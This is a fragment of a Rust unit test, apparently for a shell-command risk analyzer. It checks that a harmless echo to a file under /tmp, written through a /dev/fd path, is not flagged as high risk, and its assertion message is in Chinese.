        "echo ok > /dev/fd/../../tmp/out.txt",
    ] {
        let res = a.analyze(benign);
        assert!(
            !res.has_high_risk(),
            "合法安全设备写入 `{benign}` 不应误报高危，实际: {:?}",
            res.high_risk_matches
        );
    }
}
